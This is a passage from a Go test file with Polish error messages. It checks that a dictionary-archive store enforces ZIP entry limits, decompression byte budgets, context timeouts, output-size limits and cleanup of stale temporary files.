	if err := check(b.Bytes()); err == nil {
		t.Error("zipDirCheck przepuścił za dużo wpisów")
	}
	if err := check(zipOf(t, files)); err != nil {
		t.Errorf("zipDirCheck na zwykłym ZIP-ie: %v", err)
	}
	if err := check([]byte("PK\x03\x04 ucięty, bez katalogu centralnego")); err == nil {
		t.Error("zipDirCheck bez EOCD")
	}
}

// The counter behind the decompressor aborts regardless of headers, and the context - after the timeout.
func TestDictBudgetAndContext(t *testing.T) {
	b := &dictBudget{ctx: context.Background(), left: 10}
	if _, err := io.ReadAll(&budgetReader{r: bytes.NewReader(make([]byte, 11)), b: b}); err == nil || !strings.Contains(err.Error(), "limit") {
		t.Errorf("11 bajtów przy budżecie 10: %v", err)
	}
	b = &dictBudget{ctx: context.Background(), left: 10}
	if n, err := io.Copy(io.Discard, &budgetReader{r: bytes.NewReader(make([]byte, 10)), b: b}); err != nil || n != 10 {
		t.Errorf("10 bajtów przy budżecie 10: %d %v", n, err)
	}
	ctx, cancel := context.WithCancel(context.Background())
	cancel()
	b = &dictBudget{ctx: ctx, left: 1 << 20}
	if _, err := io.ReadAll(&budgetReader{r: bytes.NewReader(make([]byte, 5)), b: b}); err == nil || !strings.Contains(err.Error(), "za długo") {
		t.Errorf("anulowany kontekst: %v", err)
	}
	dir := t.TempDir()
	src := filepath.Join(dir, "s")
	os.WriteFile(src, zstOf(t, tarOf(t, withPrefix("d/", starDict("d", "D")))), 0o600)
	if _, _, err := normalizeDict(ctx, src, filepath.Join(dir, "o.zip"), "D"); err == nil || !strings.Contains(err.Error(), "za długo") {
		t.Errorf("normalizeDict po czasie: %v", err)
	}
	if _, err := os.Stat(filepath.Join(dir, "o.zip")); err == nil {
		t.Error("po przerwaniu został plik wynikowy")
	}
}

// The size of the resulting ZIP is enforced during writing.
func TestDictZipWriterLimit(t *testing.T) {
	cw := &countWriter{w: io.Discard, max: 10}
	if _, err := cw.Write(make([]byte, 6)); err != nil {
		t.Fatal(err)
	}
	_, err := cw.Write(make([]byte, 5))
	var bd *badDict
	if !errors.As(err, &bd) || cw.n != 6 {
		t.Errorf("zapis ponad limit: %v, n=%d", err, cw.n)
	}
}

// Old leftovers in dicts/.tmp disappear, fresh files (operations in progress) stay.
func TestDictTmpCleanup(t *testing.T) {
	st, _, err := OpenStore(t.TempDir())
	if err != nil {
		t.Fatal(err)
	}
	d, err := st.dictTmpDir()
	if err != nil {
		t.Fatal(err)
	}
	old, fresh := filepath.Join(d, "dl-stary"), filepath.Join(d, "dl-swiezy")
	os.WriteFile(old, []byte("x"), 0o600)
	os.WriteFile(fresh, []byte("x"), 0o600)
	past := time.Now().Add(-2 * dictTmpMaxAge)
	os.Chtimes(old, past, past)
	if _, err := st.dictTmpDir(); err != nil {
		t.Fatal(err)
	}
	if _, err := os.Stat(old); err == nil {
		t.Error("stara resztka została")
	}
	if _, err := os.Stat(fresh); err != nil {
		t.Error("świeży plik zniknął")
	}
}
